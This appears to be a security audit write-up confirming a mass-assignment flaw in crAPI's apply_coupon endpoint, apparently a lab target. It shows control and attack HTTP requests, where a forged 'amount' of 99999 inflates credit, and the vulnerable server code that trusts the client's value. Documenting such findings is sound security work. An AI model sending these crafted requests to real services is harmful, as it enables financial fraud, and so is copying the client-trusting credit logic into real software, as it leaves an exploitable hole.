# H12 Audit — Mass assignment on apply_coupon (independent)

**Hypothesis:** POST `/workshop/api/shop/apply_coupon` credits the user from the client-supplied request body field `amount` instead of the coupon record, allowing arbitrary credit via mass assignment.

**Auditor method:** Independent live reproduction (own users, own payloads). Source consulted only for endpoint shape and seeded coupon codes — not verifier evidence.

## Setup

1. Registered two fresh users via `POST /identity/api/auth/signup` and obtained JWTs via `/identity/api/auth/login`.
2. Seeded coupon used: `TRAC075` with catalog amount **75** (workshop/community seed data).
3. Baseline balance for new users observed as **100.0** via `GET /identity/api/v2/user/dashboard` and `GET /workshop/api/shop/products` (`credit` field).

## Controlled A/B on live target (`http://localhost:8888`)

### Control — client amount matches coupon record

```http
POST /workshop/api/shop/apply_coupon
Authorization: Bearer <user_legit JWT>
Content-Type: application/json

{"coupon_code":"TRAC075","amount":75}
```

| Step | Credit |
|------|--------|
| Before | 100.0 |
| Apply response | `{"credit":175.0,"message":"Coupon successfully applied!"}` HTTP 200 |
| After (dashboard) | 175.0 |

Delta = **+75** (matches coupon catalog amount).

### Attack — client overwrites credit increment

```http
POST /workshop/api/shop/apply_coupon
Authorization: Bearer <user_mass JWT>
Content-Type: application/json

{"coupon_code":"TRAC075","amount":99999}
```

| Step | Credit |
|------|--------|
| Before | 100.0 |
| Apply response | `{"credit":100099.0,"message":"Coupon successfully applied!"}` HTTP 200 |
| After (dashboard) | 100099.0 |

Delta = **+99999** (matches client body, **not** coupon amount 75).

### Additional check (first audit user)

User `audit_h12_1785712987@example.com`: applied `TRAC075` with `amount:99999` → credit **100099.0**. Re-apply returned *“TRAC075 Coupon code is already claimed…”* HTTP 400, confirming the coupon was accepted as valid while still honoring the attacker-chosen amount.

## Why this is mass assignment

- Request body requires both `coupon_code` and `amount` (`CouponSerializer`).
- Server loads the coupon from Mongo to verify existence, but **does not** use `coupon.amount` for the credit update.
- Credit update uses `coupon_request_body["amount"]` (client-controlled):

```python
# targets/crapi/services/workshop/crapi/shop/views.py — ApplyCouponView.post
coupon = Coupon.objects.using("mongodb").get(
    coupon_code=coupon_request_body["coupon_code"]
)
# ... AppliedCoupon create ...
user_details.available_credit += coupon_request_body["amount"]  # client amount, not coupon.amount
user_details.save()
```

Any authenticated user who knows a valid unused coupon code can set arbitrary credit by choosing `amount`.

## Verdict

**audited-confirmed** — Independently reproduced: same valid coupon yields +75 with honest amount and +99999 with attacker-supplied amount; server trusts client body for the credit increment.
